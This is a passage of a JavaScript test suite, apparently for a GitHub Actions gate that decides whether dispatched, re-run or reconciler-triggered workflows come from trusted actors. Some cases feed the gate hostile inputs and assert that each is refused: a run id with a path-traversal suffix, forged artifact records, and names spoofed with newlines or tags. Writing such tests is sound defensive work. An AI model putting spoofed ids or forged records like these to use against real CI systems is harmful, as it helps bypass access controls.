  ["the dispatcher run has no run_started_at", { dispatcher: { run_started_at: null } }],
  ["the dispatcher run has an unparsable updated_at", { dispatcher: { updated_at: "soon" } }],
  ["the dispatcher run has no run_attempt", { dispatcher: { run_attempt: null } }],
  ["this run has no created_at", { self: { created_at: null } }],
]) {
  test(`dispatcher: refused with untrusted-actor when ${label}`, async () => {
    const github = fakeGitHub(dispatcherRoutes(overrides));
    assert.deepEqual(await dispatched({ github }), STOPPED("untrusted-actor"));
  });
}

test("dispatcher: a run_attempt > 1 re-run by a listed human proceeds", async () => {
  const github = fakeGitHub(
    dispatcherRoutes({ dispatcher: { run_attempt: 2, triggering_actor: KYLE } }),
  );
  assert.deepEqual(await dispatched({ github }), PROCEED);
});

for (const [label, routes] of [
  ["the dispatcher run read", dispatcherRoute],
  ["this run's own read", selfRoute],
  ["the ancestor compare", compareRoute],
]) {
  test(`dispatcher: a failed ${label} stops with untrusted-actor`, async () => {
    const all = dispatcherRoutes();
    delete all[routes];
    assert.deepEqual(await dispatched({ github: fakeGitHub(all) }), STOPPED("untrusted-actor"));
  });
}

test("dispatcher: a bot sender with no dispatcher run id keeps today's untrusted-actor", async () => {
  const github = fakeGitHub(dispatcherRoutes());
  assert.deepEqual(await dispatched({ github, dispatcherRunId: "" }), STOPPED("untrusted-actor"));
  assert.deepEqual(github.calls, [pullRoute, HEAD_REF_ROUTE]);
});

test("dispatcher: a malformed dispatcher run id stops before any run read", async () => {
  const github = fakeGitHub(dispatcherRoutes());
  assert.deepEqual(
    await dispatched({ github, dispatcherRunId: `${DISPATCHER_RUN_ID}/../../pulls/1` }),
    STOPPED("untrusted-actor"),
  );
  assert.deepEqual(github.calls, [pullRoute, HEAD_REF_ROUTE]);
});

test("dispatcher: a head_sha that is not a SHA stops before the compare", async () => {
  const github = fakeGitHub({
    ...dispatcherRoutes({ dispatcher: { head_sha: "main" } }),
    [`GET /repos/${REPOSITORY}/compare/main...${TIP_SHA}`]: { status: "ahead" },
  });
  assert.deepEqual(await dispatched({ github }), STOPPED("untrusted-actor"));
  assert.ok(!github.calls.some((call) => call.includes("/compare/")));
});

test("dispatcher: an empty dispatcher-workflow stops even against a run with an empty path", async () => {
  const github = fakeGitHub(dispatcherRoutes({ dispatcher: { path: "" } }));
  assert.deepEqual(
    await dispatched({ github, dispatcherWorkflow: "" }),
    STOPPED("untrusted-actor"),
  );
});

test("dispatcher: a malformed own run id stops with untrusted-actor", async () => {
  const github = fakeGitHub(dispatcherRoutes());
  assert.deepEqual(await dispatched({ github, runId: "" }), STOPPED("untrusted-actor"));
});

test("dispatcher: a payload without the default branch stops with untrusted-base", async () => {
  const event = fixture("event-workflow-dispatch-dispatcher.json");
  delete event.repository.default_branch;
  const github = fakeGitHub(dispatcherRoutes());
  assert.deepEqual(await dispatched({ github, event }), STOPPED("untrusted-base"));
});

test("dispatcher: a sender named github-actions[bot] under another id is not the dispatcher bot", async () => {
  const event = fixture("event-workflow-dispatch-dispatcher.json");
  event.sender = { ...ACTIONS_BOT, id: 41898283 };
  const github = fakeGitHub(dispatcherRoutes());
  assert.deepEqual(await dispatched({ github, event }), STOPPED("untrusted-actor"));
  assert.deepEqual(github.calls, [pullRoute, HEAD_REF_ROUTE]);
});

test("dispatcher: the dispatcher check is skipped for a listed human sender", async () => {
  const event = fixture("event-workflow-dispatch-dispatcher.json");
  event.sender = KYLE;
  const github = fakeGitHub(dispatcherRoutes({ self: { triggering_actor: KYLE } }));
  assert.deepEqual(await dispatched({ github, event, triggeringActor: "kyle-sexton" }), PROCEED);
  assert.deepEqual(github.calls, [pullRoute, HEAD_REF_ROUTE, selfRoute]);
});

test("dispatcher: a dispatched run still needs a listed PR author", async () => {
  const pull = fixture("api-pull-42.json");
  pull.user = STRANGER;
  const github = fakeGitHub({ ...dispatcherRoutes(), [pullRoute]: pull });
  assert.deepEqual(await dispatched({ github }), STOPPED("untrusted-author"));
});

test("dispatcher: a re-run of the dispatched lane run by a listed human proceeds", async () => {
  const github = fakeGitHub(dispatcherRoutes({ self: { run_attempt: 2, triggering_actor: KYLE } }));
  assert.deepEqual(await dispatched({ github, triggeringActor: "kyle-sexton" }), PROCEED);
});

test("dispatcher: a re-run of the dispatched lane run by an unlisted user stops", async () => {
  const github = fakeGitHub(
    dispatcherRoutes({ self: { run_attempt: 2, triggering_actor: STRANGER } }),
  );
  assert.deepEqual(
    await dispatched({ github, triggeringActor: "stranger" }),
    STOPPED("untrusted-rerunner"),
  );
});

test("dispatcher: a re-run of the dispatched lane run by github-actions[bot] stops", async () => {
  const github = fakeGitHub(
    dispatcherRoutes({ self: { run_attempt: 2, triggering_actor: ACTIONS_BOT } }),
  );
  assert.deepEqual(await dispatched({ github }), STOPPED("untrusted-rerunner"));
});

test("dispatcher: a re-run by a listed but denied human stops", async () => {
  const github = fakeGitHub(dispatcherRoutes({ self: { run_attempt: 2, triggering_actor: KYLE } }));
  assert.deepEqual(
    await dispatched({ github, triggeringActor: "kyle-sexton", deniedActorIds: "153232337" }),
    STOPPED("untrusted-rerunner"),
  );
});

test("dispatcher: the run id is ignored on a pull_request event", async () => {
  const github = fakeGitHub({});
  assert.deepEqual(
    await gate({
      eventName: "pull_request",
      event: fixture("event-pull-request.json"),
      github,
      dispatcherRunId: DISPATCHER_RUN_ID,
      dispatcherWorkflow: DISPATCHER_WORKFLOW,
      runId: SELF_RUN_ID,
    }),
    PROCEED,
  );
  assert.deepEqual(github.calls, [selfRoute]);
});

const artifactReads = (github) => github.calls.filter((call) => call === artifactsRoute).length;

test("dispatcher: recorded proceeds with no wait", async () => {
  const sleep = fakeSleep();
  const github = fakeGitHub(dispatcherRoutes());
  assert.deepEqual(await dispatched({ github, sleep }), PROCEED);
  assert.deepEqual(sleep.waits, []);
  assert.equal(artifactReads(github), 1);
});

test("dispatcher: recorded among several dispatched ids proceeds", async () => {
  const github = fakeGitHub(
    dispatcherRoutes({
      artifacts: listing(record({ name: `pr-unblock-dispatched-38155580000-${SELF_RUN_ID}-38155589999` })),
    }),
  );
  assert.deepEqual(await dispatched({ github }), PROCEED);
});

test("dispatcher: absent, then present on the 2nd read, proceeds after one sleep", async () => {
  const sleep = fakeSleep();
  const github = fakeGitHub(
    dispatcherRoutes({
      dispatcher: { status: "in_progress" },
      artifacts: inTurn(listing(), listing(record())),
    }),
  );
  assert.deepEqual(await dispatched({ github, sleep }), PROCEED);
  assert.deepEqual(sleep.waits, [5000]);
  assert.equal(artifactReads(github), 2);
});

test("dispatcher: status in_progress, then present at the artifact read, proceeds", async () => {
  const sleep = fakeSleep();
  const github = fakeGitHub(dispatcherRoutes({ dispatcher: { status: "in_progress" } }));
  assert.deepEqual(await dispatched({ github, sleep }), PROCEED);
  assert.deepEqual(sleep.waits, []);
});

test("dispatcher: absent at the first completed, found by the extra read, proceeds", async () => {
  const sleep = fakeSleep();
  const github = fakeGitHub(
    dispatcherRoutes({
      dispatcher: dispatcherIn("in_progress", "in_progress", "completed"),
      artifacts: inTurn(listing(), listing(), listing(record())),
    }),
  );
  assert.deepEqual(await dispatched({ github, sleep }), PROCEED);
  assert.deepEqual(sleep.waits, [5000, 5000]);
  assert.equal(artifactReads(github), 3);
  assert.equal(github.calls.filter((call) => call === dispatcherRoute).length, 3);
});

test("dispatcher: absent at the first completed and at the extra read refuses after exactly one sleep", async () => {
  const sleep = fakeSleep();
  const github = fakeGitHub(
    dispatcherRoutes({ dispatcher: { status: "completed" }, artifacts: listing() }),
  );
  assert.deepEqual(await dispatched({ github, sleep }), STOPPED("untrusted-actor"));
  assert.deepEqual(sleep.waits, [5000]);
  assert.equal(artifactReads(github), 2);
});

test("dispatcher: absent on every in-progress read refuses after 24 sleeps", async () => {
  const sleep = fakeSleep();
  const github = fakeGitHub(
    dispatcherRoutes({ dispatcher: { status: "in_progress" }, artifacts: listing() }),
  );
  assert.deepEqual(await dispatched({ github, sleep }), STOPPED("untrusted-actor"));
  assert.deepEqual(sleep.waits, Array(24).fill(5000));
  assert.equal(artifactReads(github), 25);
});

test("dispatcher: completed at the last allowed read refuses with no wait past 2 min", async () => {
  const sleep = fakeSleep();
  const statuses = [...Array(25).fill("in_progress"), "completed"];
  const github = fakeGitHub(
    dispatcherRoutes({ dispatcher: dispatcherIn(...statuses), artifacts: listing() }),
  );
  assert.deepEqual(await dispatched({ github, sleep }), STOPPED("untrusted-actor"));
  assert.deepEqual(sleep.waits, Array(24).fill(5000));
});

test("dispatcher: an absent record logs the re-read with ids only", async (t) => {
  const log = t.mock.method(console, "log", () => {});
  const github = fakeGitHub(
    dispatcherRoutes({ dispatcher: { status: "completed" }, artifacts: listing() }),
  );
  assert.deepEqual(await dispatched({ github }), STOPPED("untrusted-actor"));
  assert.deepEqual(
    log.mock.calls.map((call) => call.arguments[0]),
    [
      `check-trusted-trigger: dispatcher record: absent, re-read 1 (dispatcher run ${DISPATCHER_RUN_ID}, run ${SELF_RUN_ID})`,
      "check-trusted-trigger: proceed=false reason=untrusted-actor",
    ],
  );
});

for (const [label, artifacts] of [
  ["the record has expired", listing(record({ expired: true }))],
  ["the record has no expired field", listing(record({ expired: undefined }))],
  ["the record belongs to another workflow_run.id", listing(record({ workflow_run: { ...RECORD.workflow_run, id: 38155572049 } }))],
  ["the record's workflow_run.id is a string", listing(record({ workflow_run: { ...RECORD.workflow_run, id: DISPATCHER_RUN_ID } }))],
  ["the record lists a prefix of this run's id", listing(record({ name: "pr-unblock-dispatched-3815558052" }))],
  ["the record lists this run's id with a digit more", listing(record({ name: "pr-unblock-dispatched-381555805290" }))],
  ["the record lists this run's id with a leading zero", listing(record({ name: "pr-unblock-dispatched-038155580529" }))],
  ["the record lists another run only", listing(record({ name: "pr-unblock-dispatched-38155580530" }))],
  ["the name has a trailing dash", listing(record({ name: `pr-unblock-dispatched-${SELF_RUN_ID}-` }))],
  ["the name has an empty id", listing(record({ name: `pr-unblock-dispatched--${SELF_RUN_ID}` }))],
  ["the name has another prefix", listing(record({ name: `xpr-unblock-dispatched-${SELF_RUN_ID}` }))],
  ["the name uses an underscore", listing(record({ name: `pr-unblock-dispatched_${SELF_RUN_ID}` }))],
  ["the name ends in a newline", listing(record({ name: `pr-unblock-dispatched-${SELF_RUN_ID}\n` }))],
  ["the name lists an id of 16 digits", listing(record({ name: `pr-unblock-dispatched-${SELF_RUN_ID}-1234567890123456` }))],
  ["the name is not a string", listing(record({ name: Number(SELF_RUN_ID) }))],
  ["the listing has no artifacts array", { total_count: 1 }],
  ["the listing is empty", listing()],
]) {
  test(`dispatcher: refused with untrusted-actor when ${label}`, async () => {
    const github = fakeGitHub(dispatcherRoutes({ dispatcher: { status: "completed" }, artifacts }));
    assert.deepEqual(await dispatched({ github }), STOPPED("untrusted-actor"));
  });
}

for (const status of [500, 502, 404]) {
  test(`dispatcher: an artifacts read failing with ${status} refuses with no wait`, async () => {
    const sleep = fakeSleep();
    const github = fakeGitHub(
      dispatcherRoutes({
        dispatcher: { status: "in_progress" },
        artifacts: new GitHubError(status, "artifacts"),
      }),
    );
    assert.deepEqual(await dispatched({ github, sleep }), STOPPED("untrusted-actor"));
    assert.deepEqual(sleep.waits, []);
  });
}

test("dispatcher: a dispatcher run read failing between record reads refuses", async () => {
  const sleep = fakeSleep();
  const run = { ...fixture("api-run-dispatcher.json"), status: "in_progress" };
  const github = fakeGitHub(
    dispatcherRoutes({
      dispatcher: inTurn(run, run, new GitHubError(502, "run")),
      artifacts: listing(),
    }),
  );
  assert.deepEqual(await dispatched({ github, sleep }), STOPPED("untrusted-actor"));
  assert.deepEqual(sleep.waits, [5000]);
});

test("dispatcher: a recorded run that fails the window check refuses before the record is read", async () => {
  const github = fakeGitHub(dispatcherRoutes({ self: { created_at: "2026-10-11T12:05:01Z" } }));
  assert.deepEqual(await dispatched({ github }), STOPPED("untrusted-actor"));
  assert.equal(artifactReads(github), 0);
});

test("dispatcher: a re-run attempt 2 by a listed human refuses once the record has expired", async () => {
  const github = fakeGitHub(
    dispatcherRoutes({
      dispatcher: { status: "completed" },
      self: { run_attempt: 2, triggering_actor: KYLE },
      artifacts: listing(record({ expired: true })),
    }),
  );
  assert.deepEqual(
    await dispatched({ github, triggeringActor: "kyle-sexton" }),
    STOPPED("untrusted-actor"),
  );
});

test("dispatcher: a listed human's own dispatch reads no record", async () => {
  const event = fixture("event-workflow-dispatch-dispatcher.json");
  event.sender = KYLE;
  const github = fakeGitHub(dispatcherRoutes({ artifacts: listing(), self: { triggering_actor: KYLE } }));
  assert.deepEqual(await dispatched({ github, event, triggeringActor: "kyle-sexton" }), PROCEED);
  assert.equal(artifactReads(github), 0);
});

const RECONCILER_WORKFLOW = ".github/workflows/maintenance-reconcile-lost-runs.yml";
const RECONCILER_RUN_ID = 39320000001;
const RECONCILER_HEAD = "7777777777777777777777777777777777777777";
const LOST_RUN_ID = "39310000002";
const LOST_HEAD = "6666666666666666666666666666666666666666";
const rerunRecordAt = (n) => `reconcile-rerun-${LOST_RUN_ID}-${n}-${LOST_HEAD}`;
const attemptRouteAt = (n) => `GET /repos/${REPOSITORY}/actions/runs/${LOST_RUN_ID}/attempts/${n}`;
const rerunArtifactsRouteAt = (n) => `GET /repos/${REPOSITORY}/actions/artifacts?name=${rerunRecordAt(n)}&per_page=100&page=1`;
const RERUN_RECORD = rerunRecordAt(2);
const attemptRoute = attemptRouteAt(2);
const rerunArtifactsRoute = rerunArtifactsRouteAt(2);
const reconcilerRoute = `GET /repos/${REPOSITORY}/actions/runs/${RECONCILER_RUN_ID}`;
const reconcilerCompare = `GET /repos/${REPOSITORY}/compare/${RECONCILER_HEAD}...${TIP_SHA}`;

const reconcilerRun = (overrides = {}) => ({
  id: RECONCILER_RUN_ID,
  name: "maintenance-reconcile-lost-runs",
  path: RECONCILER_WORKFLOW,
  event: "schedule",
  status: "in_progress",
  head_branch: "main",
  head_sha: RECONCILER_HEAD,
  run_attempt: 1,
  created_at: "2026-10-19T19:04:00Z",
  run_started_at: "2026-10-19T19:04:10Z",
  updated_at: "2026-10-19T19:04:50Z",
  actor: KYLE,
  triggering_actor: KYLE,
  repository: { id: 1, full_name: REPOSITORY },
  head_repository: { id: 1, full_name: REPOSITORY },
  ...overrides,
});
const lostAttempt = (overrides = {}) => ({
  id: Number(LOST_RUN_ID),
  name: "pr-verify",
  path: ".github/workflows/pr-verify.yml",
  event: "workflow_run",
  head_branch: "main",
  head_sha: LOST_HEAD,
  run_attempt: 2,
  created_at: "2026-10-19T18:40:00Z",
  run_started_at: "2026-10-19T19:04:45Z",
  actor: KYLE,
  triggering_actor: ACTIONS_BOT,
  repository: { id: 1, full_name: REPOSITORY },
  ...overrides,
});
const rerunRecord = (overrides = {}) => ({
  id: 11800000001,
  name: RERUN_RECORD,
  expired: false,
  created_at: "2026-10-19T19:04:40Z",
  updated_at: "2026-10-19T19:04:40Z",
  expires_at: "2026-10-20T19:04:39Z",
  workflow_run: {
    id: RECONCILER_RUN_ID,
    repository_id: 1,
    head_repository_id: 1,
    head_branch: "main",
    head_sha: RECONCILER_HEAD,
  },
  ...overrides,
});

function rerunRoutes({ at = 2, attempt = {}, reconciler = {}, artifacts = listing(rerunRecord({ name: rerunRecordAt(at) })), compare = { status: "ahead" }, extra = {} } = {}) {
  return {
    [commitPulls]: [fixture("api-pull-42.json")],
    [attemptRouteAt(at)]: { ...lostAttempt({ run_attempt: at }), ...attempt },
    [rerunArtifactsRouteAt(at)]: artifacts,
    [reconcilerRoute]: typeof reconciler === "function" ? reconciler : reconcilerRun(reconciler),
    [tipRoute]: TIP_REF,
    [reconcilerCompare]: compare,
    ...extra,
  };
}

function rerunEvent() {
  const event = fixture("event-workflow-run.json");
  event.repository = { ...event.repository, default_branch: "main" };
  return event;
}

function reconcilerRerun({ github, event = rerunEvent(), eventName = "workflow_run", ...rest }) {
  return gate({
    eventName,
    event,
    github,
    triggeringActor: "github-actions[bot]",
    reconcilerWorkflow: RECONCILER_WORKFLOW,
    runId: LOST_RUN_ID,
    runAttempt: "2",
    ...rest,
  });
}

test("reconciler re-run: a valid record vouches for github-actions[bot] as re-runner", async () => {
  const github = fakeGitHub(rerunRoutes());
  assert.deepEqual(await reconcilerRerun({ github }), PROCEED);
  assert.ok(github.calls.includes(rerunArtifactsRoute));
  assert.ok(github.calls.includes(reconcilerCompare));
});

test("reconciler re-run: a valid record vouches on a pull_request lane too", async () => {
  const event = fixture("event-pull-request.json");
  event.repository = { ...event.repository, default_branch: "main" };
  const github = fakeGitHub(rerunRoutes({ attempt: { event: "pull_request", head_sha: LOST_HEAD } }));
  assert.deepEqual(await reconcilerRerun({ github, event, eventName: "pull_request" }), PROCEED);
});

test("reconciler re-run: a reconciler run a listed human dispatched vouches", async () => {
  const github = fakeGitHub(rerunRoutes({ reconciler: { event: "workflow_dispatch" } }));
  assert.deepEqual(await reconcilerRerun({ github }), PROCEED);
});

test("reconciler re-run: one valid record among forged ones of the same name vouches", async () => {
  const forged = rerunRecord({ id: 11800000009, workflow_run: { id: 39320000009, head_branch: "fix/x" } });
  const github = fakeGitHub(
    rerunRoutes({
      artifacts: listing(forged, rerunRecord()),
      extra: { [`GET /repos/${REPOSITORY}/actions/runs/39320000009`]: reconcilerRun({ id: 39320000009, event: "pull_request", head_branch: "fix/x" }) },
    }),
  );
  assert.deepEqual(await reconcilerRerun({ github }), PROCEED);
});

test("reconciler re-run: a forged record whose run cannot be read does not stop the check", async () => {
  const forged = rerunRecord({ id: 11800000009, workflow_run: { id: 39320000009 } });
  const github = fakeGitHub(rerunRoutes({ artifacts: listing(forged, rerunRecord()) }));
  assert.deepEqual(await reconcilerRerun({ github }), PROCEED);
});

test("reconciler re-run: a valid record past a full page of forged ones vouches", async () => {
  const forged = Array.from({ length: 100 }, (_, i) => rerunRecord({ id: 11900000000 + i, expired: true }));
  const github = fakeGitHub(
    rerunRoutes({
      artifacts: { total_count: 101, artifacts: forged },
      extra: { [rerunArtifactsRoute.replace(/page=1$/, "page=2")]: { total_count: 101, artifacts: [rerunRecord()] } },
    }),
  );
  assert.deepEqual(await reconcilerRerun({ github }), PROCEED);
});

test("reconciler re-run: 21 forged candidates before the real record refuse after 20 run reads", async () => {
  const forgedIds = Array.from({ length: 21 }, (_, i) => 39330000000 + i);
  const forged = forgedIds.map((id, i) => rerunRecord({ id: 11900000000 + i, workflow_run: { id } }));
  const github = fakeGitHub(rerunRoutes({ artifacts: listing(...forged, rerunRecord()) }));
  assert.deepEqual(await reconcilerRerun({ github }), STOPPED("untrusted-rerunner"));
  const runReads = github.calls.filter((call) => /\/actions\/runs\/[0-9]+$/.test(call));
  assert.equal(runReads.length, 20);
  assert.ok(!github.calls.includes(reconcilerRoute));
});

test("reconciler re-run: with no record, github-actions[bot] stays an untrusted re-runner after one re-read", async () => {
  const sleep = fakeSleep();
  const github = fakeGitHub(rerunRoutes({ artifacts: listing() }));
  assert.deepEqual(await reconcilerRerun({ github, sleep }), STOPPED("untrusted-rerunner"));
  assert.equal(github.calls.filter((call) => call === rerunArtifactsRoute).length, 2);
  assert.deepEqual(sleep.waits, [5000]);
});

test("reconciler re-run: without reconciler-workflow the bot re-runner stops and no record is read", async () => {
  const github = fakeGitHub(rerunRoutes());
  assert.deepEqual(
    await reconcilerRerun({ github, reconcilerWorkflow: "" }),
    STOPPED("untrusted-rerunner"),
  );
  assert.deepEqual(github.calls, [commitPulls, `GET /repos/${REPOSITORY}/actions/runs/${LOST_RUN_ID}`]);
});

test("reconciler re-run: an unlisted re-runner with no record still stops", async () => {
  const github = fakeGitHub(rerunRoutes({ artifacts: listing() }));
  assert.deepEqual(
    await reconcilerRerun({ github, triggeringActor: "stranger" }),
    STOPPED("untrusted-rerunner"),
  );
  assert.ok(!github.calls.includes(rerunArtifactsRoute));
});

test("reconciler re-run: a record does not vouch for an unlisted PR author", async () => {
  const pull = fixture("api-pull-42.json");
  pull.user = STRANGER;
  const github = fakeGitHub({ ...rerunRoutes(), [commitPulls]: [pull] });
  assert.deepEqual(await reconcilerRerun({ github }), STOPPED("untrusted-author"));
});

test("reconciler re-run: a record does not vouch for an unlisted upstream actor", async () => {
  const event = rerunEvent();
  event.workflow_run.actor = STRANGER;
  const github = fakeGitHub(rerunRoutes());
  assert.deepEqual(await reconcilerRerun({ github, event }), STOPPED("untrusted-actor"));
  assert.ok(!github.calls.includes(rerunArtifactsRoute));
});

test("reconciler re-run: a valid record vouches for github-actions[bot] at attempt 3, the cap", async () => {
  const github = fakeGitHub(rerunRoutes({ at: 3 }));
  assert.deepEqual(await reconcilerRerun({ github, runAttempt: "3" }), PROCEED);
  assert.ok(github.calls.includes(rerunArtifactsRouteAt(3)));
  assert.ok(!github.calls.includes(rerunArtifactsRoute));
});

test("reconciler re-run: an attempt-2 record does not vouch for attempt 3", async () => {
  const github = fakeGitHub(rerunRoutes({ at: 3, artifacts: listing(), extra: { [rerunArtifactsRoute]: listing(rerunRecord()) } }));
  assert.deepEqual(await reconcilerRerun({ github, runAttempt: "3" }), STOPPED("untrusted-rerunner"));
  assert.ok(!github.calls.includes(rerunArtifactsRoute));
});

for (const [label, reconciler] of [
  ["is another workflow", { path: ".github/workflows/pr-merge.yml" }],
  ["was dispatched by an unlisted user", { event: "workflow_dispatch", actor: STRANGER }],
  ["was re-run by an unlisted user", { run_attempt: 2, triggering_actor: STRANGER }],
]) {
  test(`reconciler re-run: at attempt 3, refused when the recording run ${label}`, async () => {
    const github = fakeGitHub(rerunRoutes({ at: 3, reconciler }));
    assert.deepEqual(await reconcilerRerun({ github, runAttempt: "3" }), STOPPED("untrusted-rerunner"));
  });
}

for (const runAttempt of ["1", "4", ""]) {
  test(`reconciler re-run: attempt ${runAttempt || "(none)"} is never vouched for and nothing is read`, async () => {
    const github = fakeGitHub({ ...rerunRoutes(), ...rerunRoutes({ at: 4 }) });
    assert.deepEqual(await reconcilerRerun({ github, runAttempt }), STOPPED("untrusted-rerunner"));
    assert.deepEqual(github.calls, [commitPulls]);
  });
}

test("reconciler re-run: a denied github-actions[bot] stops before any record read", async () => {
  const github = fakeGitHub(rerunRoutes());
  assert.deepEqual(
    await reconcilerRerun({ github, deniedActorIds: "41898282" }),
    STOPPED("untrusted-rerunner"),
  );
  assert.ok(!github.calls.includes(rerunArtifactsRoute));
});

for (const [label, attempt] of [
  ["the attempt was started by someone else", { triggering_actor: KYLE }],
  ["the attempt names another run", { id: 39310000003 }],
  ["the attempt is another attempt", { run_attempt: 3 }],
  ["the attempt belongs to another repository", { repository: { id: 2, full_name: "stranger/claude-code-plugins" } }],
  ["the attempt has no head SHA", { head_sha: "main" }],
  ["the attempt started before the reconciler run", { run_started_at: "2026-10-19T19:04:09Z" }],
  ["the attempt started more than ten minutes after the reconciler run", { run_started_at: "2026-10-19T19:14:11Z" }],
  ["the attempt started before the record was written", { run_started_at: "2026-10-19T19:04:39Z" }],
]) {
  test(`reconciler re-run: refused when ${label}`, async () => {
    const github = fakeGitHub(rerunRoutes({ attempt }));
    assert.deepEqual(await reconcilerRerun({ github }), STOPPED("untrusted-rerunner"));
  });
}

test("reconciler re-run: a record naming another run or another head does not vouch", async () => {
  const others = {
    [`GET /repos/${REPOSITORY}/actions/artifacts?name=reconcile-rerun-39310000099-2-${LOST_HEAD}&per_page=100&page=1`]: listing(rerunRecord({ name: `reconcile-rerun-39310000099-2-${LOST_HEAD}` })),
    [`GET /repos/${REPOSITORY}/actions/artifacts?name=reconcile-rerun-${LOST_RUN_ID}-2-${HEAD_SHA}&per_page=100&page=1`]: listing(rerunRecord({ name: `reconcile-rerun-${LOST_RUN_ID}-2-${HEAD_SHA}` })),
  };
  const github = fakeGitHub(rerunRoutes({ artifacts: listing(), extra: others }));
  assert.deepEqual(await reconcilerRerun({ github }), STOPPED("untrusted-rerunner"));
});

for (const [label, artifacts] of [
  ["the listed artifact has another name", listing(rerunRecord({ name: `reconcile-rerun-39310000099-2-${LOST_HEAD}` }))],
  ["the record has expired", listing(rerunRecord({ expired: true }))],
  ["the record has no run id", listing(rerunRecord({ workflow_run: null }))],
  ["the record was written after the re-run started", listing(rerunRecord({ created_at: "2026-10-19T19:04:46Z" }))],
  ["the listing has no artifacts array", { total_count: 1 }],
]) {
  test(`reconciler re-run: refused when ${label}`, async () => {
    const github = fakeGitHub(rerunRoutes({ artifacts }));
    assert.deepEqual(await reconcilerRerun({ github }), STOPPED("untrusted-rerunner"));
  });
}

for (const [label, reconciler] of [
  ["the recording run is another workflow", { path: ".github/workflows/pr-merge.yml" }],
  ["the recording run is a PR branch's run", { event: "pull_request", head_branch: "fix/forge" }],
  ["the recording run is a dispatch on a PR branch", { event: "workflow_dispatch", head_branch: "fix/forge" }],
  ["the recording run is a push run", { event: "push" }],
  ["the recording run is in another repository", { repository: { id: 2, full_name: "stranger/claude-code-plugins" } }],
  ["the recording run was dispatched by an unlisted user", { event: "workflow_dispatch", actor: STRANGER }],
  ["the recording run was re-run by an unlisted user", { run_attempt: 2, triggering_actor: STRANGER }],
  ["the recording run reports another id", { id: 39320000002 }],
  ["the recording run's head is not a SHA", { head_sha: "main" }],
  ["the recording run started after the attempt", { run_started_at: "2026-10-19T19:04:46Z" }],
]) {
  test(`reconciler re-run: refused when ${label}`, async () => {
    const github = fakeGitHub(rerunRoutes({ reconciler }));
    assert.deepEqual(await reconcilerRerun({ github }), STOPPED("untrusted-rerunner"));
  });
}

test("reconciler re-run: a recording run not on the default branch's history does not vouch", async () => {
  const github = fakeGitHub(rerunRoutes({ compare: { status: "diverged" } }));
  assert.deepEqual(await reconcilerRerun({ github }), STOPPED("untrusted-rerunner"));
});

test("reconciler re-run: a tag sharing the default branch name does not vouch", async () => {
  const github = fakeGitHub({ ...rerunRoutes(), [tagRoute]: { ref: "refs/tags/main" } });
  assert.deepEqual(await reconcilerRerun({ github }), STOPPED("untrusted-rerunner"));
});

test("reconciler re-run: a payload without the default branch stops with untrusted-base", async () => {
  const event = rerunEvent();
  delete event.repository.default_branch;
  const github = fakeGitHub(rerunRoutes());
  assert.deepEqual(await reconcilerRerun({ github, event }), STOPPED("untrusted-base"));
});

test("reconciler re-run: a failed attempt read refuses", async () => {
  const github = fakeGitHub(rerunRoutes({ attempt: undefined, extra: { [attemptRoute]: new GitHubError(502, "attempt") } }));
  assert.deepEqual(await reconcilerRerun({ github }), STOPPED("untrusted-rerunner"));
});

const ACTORS_OK = { ...STOPPED("ok"), proceed: "true" };

function actorOnly({ eventName = "workflow_dispatch", event, ...rest }) {
  const github = fakeGitHub({});
  return gate({
    eventName,
    event: event ?? { sender: KYLE, repository: { full_name: REPOSITORY } },
    github,
    requirePr: "false",
    ...rest,
  }).then((outputs) => ({ outputs, calls: github.calls }));
}

test("actor-only: a listed sender and triggering actor on workflow_dispatch proceed without a PR", async () => {
  assert.deepEqual(await actorOnly({}), { outputs: ACTORS_OK, calls: [OWN_ROUTE] });
});

test("actor-only: an unlisted workflow_dispatch sender stops with untrusted-actor", async () => {
  const { outputs } = await actorOnly({ event: { sender: STRANGER } });
  assert.deepEqual(outputs, STOPPED("untrusted-actor"));
});

test("actor-only: a denied workflow_dispatch sender stops with bot-actor", async () => {
  const { outputs } = await actorOnly({ deniedActorIds: "153232337" });
  assert.deepEqual(outputs, STOPPED("bot-actor"));
});

test("actor-only: an unlisted triggering actor on workflow_dispatch stops", async () => {
  const { outputs } = await actorOnly({ triggeringActor: "stranger" });
  assert.deepEqual(outputs, STOPPED("untrusted-rerunner"));
});

test("actor-only: a push checks only the triggering actor", async () => {
  const { outputs, calls } = await actorOnly({
    eventName: "push",
    event: { sender: STRANGER },
    triggeringActor: "kyle-sexton",
  });
  assert.deepEqual(outputs, ACTORS_OK);
  assert.deepEqual(calls, [OWN_ROUTE]);
});

test("actor-only: a push with an unlisted triggering actor stops", async () => {
  const { outputs } = await actorOnly({
    eventName: "push",
    event: { sender: KYLE },
    triggeringActor: "github-merge-queue[bot]",
  });
  assert.deepEqual(outputs, STOPPED("untrusted-rerunner"));
});

test("actor-only: a push with a denied triggering actor stops", async () => {
  const { outputs } = await actorOnly({ eventName: "push", deniedActorIds: "153232337" });
  assert.deepEqual(outputs, STOPPED("untrusted-rerunner"));
});

test("actor-only: a pr-number is not read", async () => {
  const { outputs, calls } = await actorOnly({ prNumber: "42" });
  assert.deepEqual(outputs, ACTORS_OK);
  assert.deepEqual(calls, [OWN_ROUTE]);
});

for (const eventName of ["pull_request", "workflow_run", "schedule"]) {
  test(`actor-only: a ${eventName} event stops with no-pr`, async () => {
    const { outputs } = await actorOnly({ eventName });
    assert.deepEqual(outputs, STOPPED("no-pr"));
  });
}

const intake = (rest) => actorOnly({ requireKind: "human", botSenderIds: "41898282,337595936", issueAuthor: "true", ...rest });
const opened = (sender, author = sender, action = "opened") => ({ action, sender, issue: { number: 7, user: author }, repository: { full_name: REPOSITORY } });

test("intake: an issue a listed human opened proceeds", async () => {
  assert.deepEqual((await intake({ eventName: "issues", event: opened(KYLE) })).outputs, ACTORS_OK);
});

test("intake: an issue the lanes App opened proceeds as a named bot sender", async () => {
  const app = { login: "melodic-automation-lanes[bot]", id: 337595936, type: "Bot" };
  assert.deepEqual((await intake({ eventName: "issues", event: opened(app), triggeringActor: app.login, rerunner: app })).outputs, ACTORS_OK);
});

test("intake: a dispatch from github-actions[bot] proceeds as a named bot sender, and only a listed human re-runs it", async () => {
  const event = { sender: ACTIONS_BOT, repository: { full_name: REPOSITORY } };
  const bot = { triggeringActor: "github-actions[bot]", rerunner: ACTIONS_BOT };
  assert.deepEqual((await intake({ event, ...bot })).outputs, ACTORS_OK);
  assert.deepEqual((await intake({ event, ...bot, runAttempt: "2" })).outputs, STOPPED("untrusted-rerunner"));
  assert.deepEqual((await intake({ event, runAttempt: "2" })).outputs, ACTORS_OK);
});

